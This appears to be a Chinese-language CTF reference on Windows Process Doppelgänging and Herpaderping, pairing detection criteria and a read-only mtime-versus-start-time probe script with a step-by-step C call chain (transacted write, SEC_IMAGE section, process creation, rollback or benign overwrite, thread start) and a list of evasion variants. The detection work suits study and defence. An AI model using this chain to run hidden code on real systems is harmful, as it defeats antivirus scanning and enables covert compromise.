---
title: "CTF Pwn - Doppelgänging/Herpaderping/事务镂空"
categories: ["pwn"]
topics:
  - "TxF 事务内建 image section 后回滚"
  - "映射后重写磁盘文件的执行窗口"
  - "事务隔离与映像重写的检测判据"
  - "与 Ghosting/Hollowing 的时序差异"
signals:
  - "image section 建立后磁盘文件内容又发生变化"
  - "GetMappedFileNameW 对主模块返回失败，但 FileObject 路径有效"
  - "系统中存在与目标文件相关的活动 TxF 事务"
  - "MmDoesFileHaveUserWritableReferences 对映像文件返回非零"
  - "进程启动后同一 PID 仍持有映像文件的写句柄"
  - "文件哈希在进程启动前后不一致，且 USN 日志缺少对应写记录"
  - "Defender 对 Doppelgänging 报毒而对 Herpaderping 静默"
  - "事务回滚后 section 仍可执行，磁盘上无对应内容"
load_when: "需要区分事务回滚、映射后重写与删除挂起三条无文件执行路径，或判定影像与磁盘不一致的成因时加载本文"
---

# CTF Pwn - Doppelgänging/Herpaderping/事务镂空

> **适用版本**：Windows Vista 起引入 TxF，Win7–11 24H2 与 Server 2012 R2–2025 均保留事务 API；Doppelgänging 依赖 TxF 可用性，Herpaderping 依赖 on-write 扫描时机，二者在 2024–2026 的 EDR 上表现差异很大
> **最后更新**：2026-12-14
> **覆盖**：事务回滚（Doppelgänging）、映射后重写（Herpaderping）、事务镂空三类路径的时序、参数契约与检测判据
> **参考**：Herpaderping、TxF 弃用、NtCreateSection/SEC_IMAGE
> **边界**：删除挂起（delete-pending）路径见 `pwn-process-ghosting.md`；不涉及文件对象的纯 section 跨进程映射见 `pwn-section-remote-map.md`；三者共用 `pwn-thread-create-primitives.md` 的执行原语

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

这三条路径的共性不是「文件不见了」，而是「文件曾以不同内容存在过」。判据要围绕映像与磁盘的一致性展开：

1. 看到映像文件在进程启动时刻之后仍有写操作 → 意味着走的是 Herpaderping 式「先映射、再重写」窗口 → 用文件最后写时间与进程创建时间做差，正差即为疑似。
2. 看到 `GetMappedFileNameW` 对主模块失败，而 `NtQueryInformationFile`/FileObject 仍能取到路径 → 意味着文件被事务隔离过（Doppelgänging 的已知副作用）→ 改用 FileObject 路径恢复，避免直接判「无文件映像」。
3. 看到 `fsutil transaction list` 或事务日志里有与目标文件同目录的活动事务 → 意味着 section 可能在事务内建立 → 记录事务 GUID 与提交/回滚结果，回滚成功是所有后续判定的前提。
4. 看到 `MmDoesFileHaveUserWritableReferences` 对映像的 FILE_OBJECT 返回非零 → 意味着存在用户态可写引用，section coherency 已被破坏 → 这是 EDR 侧的高置信判据，可直接作为「映像被改写」证据。
5. 看到进程启动后磁盘文件哈希与运行中映像哈希不同 → 意味着映像来自旧内容或事务视图 → 分别对磁盘、内存各取一次 SHA-256，并记录取样时刻。
6. 看到 on-write 扫描日志只有一个写事件，但文件内容与基线不符 → 意味着扫描延迟到了 `IRP_MJ_CLEANUP` 之后，错过映射前的最后一次写 → 检查扫描器注册的时机而非结果。
7. 看到同一测例上 Defender 报 Doppelgänging 却不报 Herpaderping → 意味着两条路径的静态特征与写入时序不同，不能互相替代 → 按厂商签名而非「是否无文件」归类。
8. 看到 USN 日志里有文件创建却没有任何数据写记录，文件却含有可执行内容 → 意味着内容写在事务视图里且从未提交 → 交叉比对 `$Extend\$UsnJrnl` 与进程启动时间。
9. 看到父进程在极短时间窗内先 `CreateFileTransacted` 后 `NtCreateSection` → 意味着事务与 section 在同一线程内耦合 → 拉调用栈，注意 `NtCreateSection` 的 `FileHandle` 来自事务。
10. 看到进程映像的校验和/签名与磁盘副本不匹配，但 PE 结构合法 → 意味着映像不是磁盘上的那一份 → 优先做「同路径、不同内容」的判定，而不是找「另一个文件」。

## 核心知识点

### 四条路径的时序对照

| 路径 | 关键时序 | 与磁盘的关系 | 主要检测面 |
| --- | --- | --- | --- |
| Process Hollowing | `map → modify section → execute` | 磁盘文件从未改变，映像被改写 | 私有页可写引用、节表与磁盘不一致 |
| Doppelgänging | `transact → write → map → rollback → execute` | 写只存在于事务视图，回滚后磁盘无痕 | `GetMappedFileName` 失败、事务残留、section 与文件解耦 |
| Herpaderping | `write → map → rewrite disk → execute → close` | 磁盘最终是「另一个文件」，映射仍是旧内容 | 映射后文件改写、`MmDoesFileHaveUserWritableReferences` |
| Process Ghosting | `delete pending → write → map → close(delete) → execute` | 文件从未以可打开形式落到目录项 | 主模块路径不可解析、`FileObject` 指向已删除文件 |

共同点：执行前都有一个「文件系统视图与映像视图不一致」的窗口；区别在于窗口由谁打开（事务、写句柄、删除标记）。写出判据时先定位窗口的打开者，再谈检测。

### TxF 事务如何让 section 与磁盘解耦

`CreateFileTransacted` 在事务中打开文件，写入只进入事务视图；事务未提交时，事务外的打开看不到这些内容，提交后才可见，回滚则整体丢弃。`NtCreateSection(SEC_IMAGE)` 只要拿到有效文件句柄即可建立映像，**不要求内容已经提交**。于是出现一个反直觉的结果：回滚事务后，section 已经引用的页仍然有效，进程可以继续从这些页执行，而磁盘上对应的内容从未存在。

这也解释了 Doppelgänging 的检测难点：删除/回滚发生在映射之后，`GetMappedFileNameW` 在事务隔离下可能拿不到文件名，取证工具会误判为「匿名映像」。正确做法是沿 `FILE_OBJECT->FileName` 走，而不是依赖 Win32 的路径查询。

### Herpaderping：映射后重写、执行前关闭

顺序是 `write → map(SEC_IMAGE) → NtCreateProcessEx → 用同一文件句柄重写磁盘内容 → NtCreateThreadEx → close`。执行前的重写让磁盘上留下一个「人畜无害」的文件，而进程映像来自重写前的页。作者的关键结论是：若安全产品的 on-write 扫描延迟到 `IRP_MJ_CLEANUP`（最后一个写句柄关闭）才做，就会去扫描重写后的干净内容，从而漏掉真正执行的那一份。

可复现的判据因此落在「时间关系」上，而不是「内容比对」：同一路径在进程创建后又被写、且写句柄属于同一进程，这是强信号。反之，只比对最终磁盘哈希与内存哈希，会在「磁盘干净、内存旧内容」时得到看似正常的结论。

### 检测：扫描时机与 FILE_OBJECT 可写引用

两条互补的检测线：

- **时机线**：把 image section 的建立与文件写事件对齐。若「映射」早于「最后一次写」，且写发生在同一进程内，则命中 Herpaderping 式窗口；若「映射」发生在事务回滚之前，则命中 Doppelgänging。
- **对象线**：遍历 image section 的 `FILE_OBJECT`，检查可写引用（`MmDoesFileHaveUserWritableReferences`）与 `DeletePending` 位。可写引用非零意味着 section 与文件已不连贯，这在四条路径里都会出现，是比路径字符串更稳的判据。

两者都不依赖「文件是否存在于磁盘」，因此不会被「重写后删掉」「回滚后不存在」这类表层现象绕过。

### CTF 复现要点

最小复现只需要三个条件：事务 API 可用（`CreateFileTransacted` 或其原生等价的 `NtCreateFile` + 事务句柄）、一个结构合法的 PE、以及能在回滚后继续持有 section 句柄的进程。**不需要**管理员权限（用户可写目录即可），但需要目标文件系统支持 TxF，且安全产品未在写路径上做前置拦截。题面若给出「回滚后进程仍运行、磁盘无对应文件」的描述，优先按 Doppelgänging 建模；若给出「磁盘文件被换成无害样本」，按 Herpaderping 建模。

### 时效性：当前版本窗口与失效分层

| 能力/检查点 | 引入窗口 | 当前状态（2026-12） | 说明与被谁取代 |
| --- | --- | --- | --- |
| TxF（`CreateFileTransacted`/`NtCreateSection` in transaction） | Vista 起 | 条件可用 | 微软已声明考虑在未来版本弃用，建议 `ReplaceFile`/ESE/SQL Filestream 替代，依赖面持续收窄 |
| Doppelgänging（事务回滚后执行） | 2017（Black Hat EU） | 条件可用但检出率高 | 已知 Windows Defender 可直接检出；操作系统亦修过其导致的崩溃，难称稳定路径 |
| Herpaderping（映射后重写） | 2020-07 上报 MSRC | 可用 | MSRC 2020-08 结论为「有效但未达 servicing 门槛」，无修复；依赖 on-write 扫描时机 |
| on-write 扫描前移到 `IRP_MJ_CLEANUP` 之前 | 2021–2024 主流 EDR | 可用（对抗面） | 时机线被补齐后，Herpaderping 的窗口显著缩小 |
| `MmDoesFileHaveUserWritableReferences` 类检查 | Win8+，被 EDR 广泛采用 | 可用（检测面） | 对四条路径通用，2024 仍在公开检测清单中 |
| `GetMappedFileName` 事务隔离副作用 | 2017 起被记录 | 仍存在 | 可作为 Doppelgänging 的指纹，但也可能误伤事务型应用 |
| 交易型 NTFS 在 Server 版本的默认启用 | 长期一致 | 条件可用 | 客户端版本与服务器版行为需分别验证，不可跨版本套用结论 |
| 替代执行面 | 2025-04 Waiting Thread Hijacking、2025-06 PoolParty 等 | 条件可用 | 不再依赖文件系统窗口，检测重心转向线程与内存，见 `pwn-thread-create-primitives.md` |

## 攻击链与解题流程

### Step 1：选定路径并验证前置条件

**目的**：在事务与重写两条路径间做选择，避免在一个不可用的原语上反复调试。

**命令**：

```powershell
[Environment]::OSVersion.Version.ToString()
fsutil transaction list            # 需管理员；确认事务子系统在运行
Get-Volume C | Select-Object FileSystemType, DriveType
```

```c
// 最小可用性探测：能否在事务中打开并写入
HANDLE hTx = NULL;
CreateTransaction(NULL, NULL, TRANSACTION_DO_NOT_PROMOTE, 0, 0, INFINITE, NULL, &hTx);
HANDLE hFile = CreateFileTransactedW(L"C:\\tmp\\t.bin", GENERIC_WRITE | GENERIC_READ,
                                     FILE_SHARE_READ | FILE_SHARE_WRITE, NULL,
                                     CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL, hTx, NULL, NULL);
```

**失败分支**：`CreateTransaction` 失败（`ERROR_CALL_NOT_IMPLEMENTED`/权限不足）→ 事务路径不可用，改走 Herpaderping 的纯重写路径；`CreateFileTransactedW` 返回 `ERROR_INVALID_FUNCTION` → 目标卷不支持 TxF，不要尝试用 `MoveFileTransacted` 绕过。

### Step 2：写入「被执行的那一份」映像

**目的**：让事务视图（或重写前）持有真正要执行的 PE，同时让磁盘最终呈现另一个内容。

**命令**：

```c
// 事务路径：写入后不要提交
WriteFile(hFile, pe_buf, pe_len, &written, NULL);
// 重写路径：先正常写入待执行内容，稍后用同一句柄覆盖为无害内容
```

**失败分支**：写入长度不足导致 `SEC_IMAGE` 解析失败 → 先用 `dumpbin /headers` 校验；事务内写入返回 `ERROR_TRANSACTION_NOT_ACTIVE` → 事务句柄已回滚或提交，重建事务。

### Step 3：建立 SEC_IMAGE section 并派生进程

**目的**：在回滚/重写之前把映像固定下来，这是两条路径共同的关键一步。

**命令**：

```c
LARGE_INTEGER zero = {0};
HANDLE hSection = NULL;
NtCreateSection(&hSection, SECTION_ALL_ACCESS, NULL, &zero,
                PAGE_READONLY, SEC_IMAGE, hFile);   // hFile 可来自事务

HANDLE hProc = NULL;
NtCreateProcessEx(&hProc, PROCESS_ALL_ACCESS, NULL, (HANDLE)-1, 0,
                  hSection, NULL, NULL, FALSE);
```

**失败分支**：`STATUS_INVALID_IMAGE_FORMAT` → PE 结构问题，与路径选择无关；`STATUS_ACCESS_DENIED` → 事务句柄的访问位不足，补 `GENERIC_READ`；进程句柄为空但 section 成功 → 检查 `NtCreateProcessEx` 参数顺序（`Flags` 在 `SectionHandle` 之前）。

### Step 4：制造视图分裂（回滚或重写）

**目的**：让磁盘与映像分道扬镳，这一步是三条路径的分界点。

**命令**：

```c
// Doppelgänging：回滚事务，磁盘上不留下任何写入痕迹
RollbackTransaction(hTx);
CloseHandle(hTx);

// Herpaderping：用同一句柄把磁盘内容改写为无害文件，再关闭
SetFilePointer(hFile, 0, NULL, FILE_BEGIN);
WriteFile(hFile, benign_buf, benign_len, &written, NULL);
SetEndOfFile(hFile);
```

**失败分支**：回滚后 section 句柄失效（`STATUS_INVALID_HANDLE`）→ 说明该构建上 section 与事务生命周期绑定，改走重写路径；重写时 `ERROR_SHARING_VIOLATION` → 缺少 `FILE_SHARE_WRITE`，重开句柄会让 section 与文件脱钩，需在 Step 2 前就设好共享位。

### Step 5：插入首线程并做一致性取证

**目的**：触发执行，同时留下可判定的证据，供复盘与检测规则验证。

**命令**：

```c
HANDLE hThread = NULL;
NtCreateThreadEx(&hThread, THREAD_ALL_ACCESS, NULL, hProc,
                 entry_addr, NULL, 0, 0, 0, 0, NULL);
WaitForSingleObject(hThread, 5000);
```

```powershell
# 时间关系取证：文件最后写时间应晚于进程创建时间（Herpaderping 特征）
Get-Process -Id 1234 | Select-Object Id, StartTime, Path
(Get-Item C:\tmp\t.bin).LastWriteTime
```

**失败分支**：进程创建通知回调拒绝（`STATUS_ACCESS_DENIED`）→ 记录安全产品策略，勿反复重试；线程立即退出 → 入口/参数块未写；回滚路径下进程无法启动 → 事务与 section 的生命周期在本构建上耦合，降级为 Herpaderping 或 Ghosting（`pwn-process-ghosting.md`）。

## 常见变体与绕过

1. **纯事务镂空（只写不执行）**：事务内改写 PE 的 `.text`，回滚后磁盘完全干净，用于「篡改后取证无痕」。失效条件：没有执行就没有 section，检测面转为事务日志本身。
2. **事务 + 正常文件**：不新建映像，只让已存在的 DLL 在事务内被改、映射后回滚。失效条件：`LoadLibrary` 会再次读盘，回滚后加载必然失败，除非在映射前已固定 section。
3. **Herpaderping 的「先映射后重写再执行」严格序**：把重写放在 `NtCreateProcessEx` 之后、线程创建之前。失效条件：EDR 若在进程创建事件里立即做哈希比对，会直接命中。
4. **重写为同尺寸无害映像**：保持 `SizeOfImage` 与节表布局一致，降低结构差异。失效条件：`MmDoesFileHaveUserWritableReferences` 与节内容校验不看尺寸。
5. **多句柄分工**：一个句柄映射、另一个句柄重写，规避「同句柄」启发式。失效条件：`FILE_OBJECT` 层面仍指向同一文件对象，可写引用计数照样非零。
6. **事务内建 section + 提交后再删除**：用提交代替回滚，再以 delete-pending 收尾，混合两条路径。失效条件：删除后的 section 校验与 Ghosting 同构，转 `pwn-process-ghosting.md` 的判据。
7. **Phantom DLL Hollowing**：以事务隔离方式改写 DLL 的 `.text`，再映射进宿主。失效条件：`GetMappedFileName` 失败这一副作用无法避免，反而成为指纹。
8. **跨卷/网络路径**：把文件放到不支持 TxF 的卷上，强制走重写路径。失效条件：`CreateFileTransacted` 直接失败，等于放弃 Doppelgänging。
9. **回滚后延迟执行**：回滚与线程创建之间插入较长睡眠，试图错开事件关联。失效条件：两者在同一 PID 的调用序列里仍然相邻，时间线对齐即可恢复。
10. **与 Ghosting 组合**：事务写 → 映射 → 回滚 → 置 delete-pending → 关闭。失效条件：多一次删除动作反而增加可观测点，收益低于复杂度。

## 工具与脚本模板

1. `dumpbin /headers`：确认待执行 PE 的结构合法性，`SEC_IMAGE` 对节表极敏感。
2. `fsutil transaction list` / `fsutil transaction query`：列出活动事务，观察回滚前后的状态迁移（需管理员）。
3. Process Hacker / System Informer：查看进程 `Image` 路径与「文件已被删除/替换」提示。
4. WinDbg `!object \FileSystem` 与 `dt nt!_FILE_OBJECT`：沿 `FileName`、`DeletePending`、`SectionObjectPointer` 取真实路径。
5. `sigcheck -h`：在进程启动前后各取一次磁盘哈希，形成时间序列而非单点快照。
6. `handle.exe -p <pid>`：确认进程仍持有映像文件的写句柄（Herpaderping 的必要条件）。
7. Volatility3 `windows.vadinfo`：内存镜像里比对 VAD 路径与磁盘文件是否存在。
8. `logman start ti -p Microsoft-Windows-Threat-Intelligence -o ti.etl`：采集映射与写事件，用于时机线判定。
9. pe-sieve / hollows_hunter：检测「映像与备份不一致」，对四条路径通用。
10. `Get-FileHash` 批量基线：对目录做启动前快照，配合进程启动时间做差集。
11. 下列只读脚本，用「文件最后写时间 vs 进程创建时间」定位疑似 Herpaderping 窗口。

```python
# view_split_probe.py —— 只读：找出「进程启动后映像文件仍被改写」的进程
# 原理：Herpaderping 要求在映射之后重写磁盘，故文件 mtime 会晚于进程创建时间
# 用法：python view_split_probe.py [秒级容差，默认 2]
import ctypes
import ctypes.wintypes as wt
import os
import sys

PROCESS_QUERY_LIMITED_INFORMATION = 0x1000
k32 = ctypes.WinDLL("kernel32", use_last_error=True)
k32.OpenProcess.restype = wt.HANDLE
k32.OpenProcess.argtypes = [wt.DWORD, wt.BOOL, wt.DWORD]
k32.GetProcessTimes.argtypes = [
    wt.HANDLE,
    ctypes.POINTER(wt.FILETIME), ctypes.POINTER(wt.FILETIME),
    ctypes.POINTER(wt.FILETIME), ctypes.POINTER(wt.FILETIME),
]
k32.QueryFullProcessImageNameW.argtypes = [
    wt.HANDLE, wt.DWORD, wt.LPWSTR, ctypes.POINTER(wt.DWORD)
]
k32.K32EnumProcesses.argtypes = [
    ctypes.POINTER(wt.DWORD), wt.DWORD, ctypes.POINTER(wt.DWORD)
]
k32.CloseHandle.argtypes = [wt.HANDLE]

EPOCH_DELTA = 116444736000000000  # 1601-01-01 到 1970-01-01 的 100ns 计数


def filetime_to_unix(ft):
    return (ft.dwHighDateTime << 32 | ft.dwLowDateTime) / 1e7 - EPOCH_DELTA / 1e7


def list_pids():
    buf = (wt.DWORD * 4096)()
    need = wt.DWORD()
    if not k32.K32EnumProcesses(buf, ctypes.sizeof(buf), ctypes.byref(need)):
        return []
    return list(buf)[: need.value // ctypes.sizeof(wt.DWORD)]


def probe(pid, slack):
    h = k32.OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, False, pid)
    if not h:
        return None
    try:
        name = ctypes.create_unicode_buffer(32768)
        size = wt.DWORD(len(name))
        if not k32.QueryFullProcessImageNameW(h, 0, name, ctypes.byref(size)):
            return None
        c, e, k, u = (wt.FILETIME() for _ in range(4))
        if not k32.GetProcessTimes(h, c, e, k, u):
            return None
        started = filetime_to_unix(c)
    finally:
        k32.CloseHandle(h)

    path = name.value
    if not path or not os.path.exists(path):
        return None
    mtime = os.stat(path).st_mtime
    if mtime > started + slack:
        # 进程启动之后磁盘文件仍在变化：映射后重写窗口
        return pid, path, started, mtime
    return None


def main():
    slack = float(sys.argv[1]) if len(sys.argv) > 1 else 2.0
    for pid in list_pids():
        if pid <= 4:
            continue
        hit = probe(pid, slack)
        if hit:
            _, path, started, mtime = hit
            print(f"[!] pid={pid} path={path}")
            print(f"    进程创建={started:.0f} 文件改写={mtime:.0f} 差={mtime - started:.0f}s")


if __name__ == "__main__":
    main()
```

## 易错点与验证

| 错误现象 | 根因 | 验证方法 |
| --- | --- | --- |
| `RollbackTransaction` 后进程启动即崩 | 该构建上 image section 与事务绑定，回滚使底层文件对象失效 | 回滚前后各查一次 section 句柄状态；崩溃则改走 Herpaderping |
| `CreateFileTransactedW` 返回 `ERROR_INVALID_FUNCTION` | 目标卷或文件系统不支持 TxF（网络卷、部分压缩卷） | `Get-Volume` 看文件系统类型；换到 NTFS 本地卷重试 |
| 重写磁盘时 `ERROR_SHARING_VIOLATION` | 打开文件时未共享写，或 section 已独占 | 在 Step 2 前把 `FILE_SHARE_READ|WRITE|DELETE` 全开 |
| `GetMappedFileNameW` 失败被误判为「匿名映像」 | 事务隔离导致路径查询失败，属已知副作用 | 改由 `FILE_OBJECT->FileName` 取路径，二者比对 |
| 磁盘哈希与内存哈希一致，但怀疑被重写 | 取样时刻都在重写之前，或磁盘已是重写后的干净内容 | 按时间序列取样（启动前后各一次），而非单点比对 |
| on-write 扫描未告警 | 扫描延迟到 `IRP_MJ_CLEANUP`，只看到重写后的内容 | 检查扫描器注册的事件类型与关闭句柄的时机 |
| 事务提交后再建 section，映射内容与预期不符 | 提交使磁盘可见，但 section 在提交前已固定旧视图 | 明确 section 建立与提交/回滚的先后，写进复现记录 |
| `NtCreateSection` 成功但 `NtCreateProcessEx` 返回 `STATUS_INVALID_PARAMETER` | 参数顺序或 section 属性不匹配（非 `SEC_IMAGE`） | 打印 `AllocationAttributes`；确认 `SEC_IMAGE` 位已置 |

## 进阶方向

- **与删除挂起合并**：`pwn-process-ghosting.md` 的 delete-pending 路径可以把「事务窗口」替换为「删除窗口」，两者判据可交叉验证，但组合使用会增加可观测点。
- **不落盘的远程执行**：`pwn-section-remote-map.md` 讨论纯 section 跨进程映射，可避开文件系统窗口，代价是需要 `PROCESS_VM_OPERATION` 句柄。
- **线程与归因**：`pwn-thread-create-primitives.md` 覆盖 `NtCreateThreadEx`/`RtlCreateUserThread` 的差异，决定首个线程这个归因点是否成立。
- **线程池与 APC 路径**：`pwn-queue-user-apc2.md` 与 `pwn-poolparty-injection.md` 提供不新建线程的执行面，用于消除「线程创建事件」这一强信号。
- **取证流水线**：把 VAD 路径恢复、`FILE_OBJECT` 解析、事务日志三者串起来，回答「谁建立了 section、内容从哪来、何时被改写」。
- **TxF 弃用的长期影响**：跟踪微软对 TxF 的弃用节奏，Doppelgänging 的适用面会随事务 API 的收缩而进一步退化，相关判据应标好版本窗口。

## 参考来源

1. jxy-s, *Herpaderping*（2020）：映射后重写、执行前关闭的完整流程，含与 Doppelgänging/Ghosting 的对照表、MSRC 处理结论与受影响版本清单。https://jxy-s.github.io/herpaderping/ （访问于 2026-12-14）
2. Microsoft Learn, *Deprecation of TxF*：微软对事务型 NTFS 的弃用立场与替代方案，决定 Doppelgänging 的长期可用性。https://learn.microsoft.com/en-us/windows/win32/fileio/deprecation-of-txf （访问于 2026-12-14）
3. Microsoft Learn, *NtCreateSection*（ntifs）：`SEC_IMAGE` 与 section 访问位的参数契约，事务句柄可作 `FileHandle` 传入的依据。https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/ntifs/nf-ntifs-ntcreatesection （访问于 2026-12-14）
4. Microsoft Learn, *SetFileInformationByHandle*：`FileDispositionInfo` 等文件信息类的等价说明，用于对照事务路径下的删除语义。https://learn.microsoft.com/en-us/windows/win32/api/fileapi/nf-fileapi-setfileinformationbyhandle （访问于 2026-12-14）
5. Black Hat EU 2017, *Lost in Transaction: Process Doppelgänging*（Tal Liberman、Eugene Kogan）：原始技术论文，事务回滚后执行的权威描述。https://www.blackhat.com/docs/eu-17/materials/eu-17-Liberman-Lost-In-Transaction-Process-Doppelganging.pdf （访问于 2026-12-14）
6. Black Lantern Security, *Detecting Process Injection*（2024-07-16）：把 Doppelgänging/Phantom DLL Hollowing 归入检测面，并给出 `GetMappedFileNameW` 失败与 `MmDoesFileHaveUserWritableReferences` 的用法。https://blog.blacklanternsecurity.com/p/detecting-process-injection （访问于 2026-12-14）
7. Elastic Security Labs, *Process Ghosting*（2021-06-15）：同一族技术中「删除挂起」路径的披露，含四条路径的时序对照，用于本文分界。https://www.elastic.co/blog/process-ghosting-a-new-executable-image-tampering-attack （访问于 2026-12-14）
8. hasherezade, *process_doppelganging*（PoC 仓库）：事务 + section + 回滚的最小复现顺序，用于核对 Step 2–4 的调用次序。https://github.com/hasherezade/process_doppelganging （访问于 2026-12-14）
